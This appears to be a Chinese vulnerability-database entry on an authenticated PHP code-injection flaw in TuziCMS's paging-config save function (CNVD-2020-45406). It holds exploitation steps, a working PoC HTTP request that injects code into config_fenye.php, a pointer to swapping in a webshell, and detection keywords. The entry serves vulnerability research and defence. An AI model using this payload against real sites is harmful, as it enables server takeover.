---
id: web-php-rce-tuzicms-do-fenye-config-write-rce
title: TuziCMS do_fenye 分页配置写入代码注入：I() 默认过滤不转义单引号，值闭合数组元素写入 config_fenye.php 执行（CNVD-2020-45406）
type: scenario
domain: web
path: web/php/rce
technique: tuzicms-config-file-write-code-injection
aliases:
- TuziCMS do_fenye getshell
- config_fenye.php 代码注入
- TuziCMS 命令执行 CNVD-2020-45406
- 分页配置写入 RCE
tags:
- php
- thinkphp
- cms
- rce
- config-injection
- file-write
- webshell
- nday
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: TuziCMS v3.0（CNVD-2020-45406 描述）
verification:
  verified_by: verifier-V846
  verified_at: '2026-11-16T04:52:42+08:00'
  notes: 已对照原文与图05-14核对：CNVD-2020-45406 描述 TuziCMS v3.0 do_fenye（原文环境登录页显示 v2.0.6，故 2.0.6 亦存在该功能点）、do_fenye 四参数 array_merge→'KEY'=>'值' 拼接写 config_fenye.php、DEFAULT_FILTER=htmlspecialchars,strip_tags 不转义单引号、payload 11', phpinfo(), // 闭合写入并执行均与原文一致；affected_versions 保留 CNVD 标注 v3.0。未验证点：未复跑
---

## 一句话结论

TuziCMS 后台 `SystemController::do_fenye()` 把 POST 的四个分页参数逐项拼进 `'KEY'=>'值',` 形式的 PHP 配置源码并 `file_put_contents` 到 `CONF_PATH/config_fenye.php`；`I()` 的默认过滤 `htmlspecialchars,strip_tags` 不转义单引号，提交 `PAGE_ARTICLE__HOME=11', phpinfo(), //` 即可闭合数组元素、写入任意 PHP 代码，配置文件随后被框架加载执行，形成后台 getshell（CNVD-2020-45406）。

## 原理

- **写入逻辑**：`do_fenye()` 对 `PAGE_ARTICLE__HOME`、`PAGE_PRODUCT__HOME`、`PAGE_PHOTO__HOME`、`PAGE_DOWNLOAD__HOME` 四个键分别执行：
  ```php
  $cache_index = array('PAGE_ARTICLE__HOME' => C('PAGE_ARTICLE__HOME'));
  $cache_index_post = array('PAGE_ARTICLE__HOME' => I('post.PAGE_ARTICLE__HOME'));
  $cache_index_ok = array_merge($cache_index, $cache_index_post);
  ...
  $settingstr = "<?php \n return array(\n";
  foreach($cache_index_ok as $key=>$v){
      $settingstr .= "\n\t'".$key."'=>'".$v."',\n";
  }
  ...
  $settingstr .= "\n);\n?>\n";
  file_put_contents(CONF_PATH."config_fenye.php", $settingstr);
  ```
  值 `$v` 被直接包进单引号，没有任何转义；`file_put_contents` 把结果写到 `App/Common/Conf/config_fenye.php`。
- **过滤为何无效**：`I()` 未指过滤函数时取 `C('DEFAULT_FILTER')`，本项目配置为 `'htmlspecialchars,strip_tags'`。`htmlspecialchars` 默认 `ENT_COMPAT` 只转双引号、不转单引号；`strip_tags` 只删除标签。单引号原样进入配置文件，payload 中的 `<?php` 标签也不会出现在值里（代码注入在 PHP 模式下闭合字符串，不需要尖括号）。
- **闭合构造**：`'PAGE_ARTICLE__HOME'=>'11',phpinfo(),//',` —— 值 `11', phpinfo(), //` 先闭合值的右单引号，插入 `phpinfo(),`，再用 `//` 注释掉本行剩余内容（原右单引号与逗号），数组语法保持合法。
- **执行点**：`config_fenye.php` 位于 CONF_PATH，被 `C()` 配置加载流程 `require/include`，下一次触发配置加载的请求即执行注入代码；原文用 `phpinfo()` 验证，换成写马/命令执行函数即为完整 RCE。
- **权限要求**：方法开头用 `$_SESSION['id']` 查 Admin 表并判断 `admin_type`（非超级管理员直接 error），因此需要已登录的后台管理员会话。

## 触发条件

- 目标为 TuziCMS（do_fenye 存在于 `App/Manage/Controller/SystemController.class.php`）。
- 攻击者持有后台管理员会话（或能通过后台 SQL 注入等取得）。
- `CONF_PATH`（`App/Common/Conf/`）对 Web 进程可写。
- 配置写入后能被重新加载（访问任意触发 C() 加载的页面）。

## 利用步骤

1. 登录后台，访问分页设置页面，抓取 `POST /index.php/Manage/System/do_fenye` 请求。
2. 将 `PAGE_ARTICLE__HOME` 改为 `11', phpinfo(), //`，其余三个字段保持合法值（如 `6`、`8`、`8`）。
3. 提交后查看 `App/Common/Conf/config_fenye.php` 内容，出现 `'PAGE_ARTICLE__HOME'=>'11',phpinfo(),//',`。
4. 访问会加载该配置的页面，`phpinfo()` 执行；替换 payload 为写 webshell 或 `assert`/命令执行函数即可控制服务器。

## PoC

```http
POST /tuzicms-master/index.php/Manage/System/do_fenye HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>
Content-Type: application/x-www-form-urlencoded

PAGE_ARTICLE__HOME=11',%20phpinfo(),%20//&PAGE_PRODUCT__HOME=6&PAGE_PHOTO__HOME=8&PAGE_DOWNLOAD__HOME=8
```

写入后的配置文件：

```php
<?php
return array(
    'PAGE_ARTICLE__HOME'=>'11', phpinfo(), //',
    'PAGE_PRODUCT__HOME'=>'6',
    'PAGE_PHOTO__HOME'=>'8',
    'PAGE_DOWNLOAD__HOME'=>'8',
);
```

## 变体与关联

- 同属“后台配置写入代码注入”：`var_export` + `stripslashes` 还原裸单引号的变体见 [[web-php-rce-var-export-stripslashes-config-injection]]；ZhiCms 站配置写入见 [[web-php-rce-zhicms-manage-set-siteconfig-write]]；迅睿 CMS cron 配置写入见 [[web-php-rce-xunruicms-cron-config-write-include-rce]]。
- 通用原理：把用户值拼进 PHP 源码字符串时只做 `htmlspecialchars`/`strip_tags` 之类的输出过滤无效，必须用 `var_export`/`json_encode` 加严格转义或白名单数值。
- 前置链：后台 SQL 注入取管理员哈希见同文章 [[web-generic-sqli-tuzicms-manage-id-where-concat]]。

## 检测与防御

- 配置值必须按类型校验（分页数应为整数，`intval` 后写入）；生成配置使用 `var_export` 且不得再 `stripslashes`。
- `App/Common/Conf/` 目录移出可写范围或设为只读，配置文件内容做完整性监控。
- 检测：`config_fenye.php` 内容变化；POST 中出现单引号、括号、`//`、`phpinfo`、`system`、`eval` 等特征；后台设置接口写入后紧跟异常页面请求。
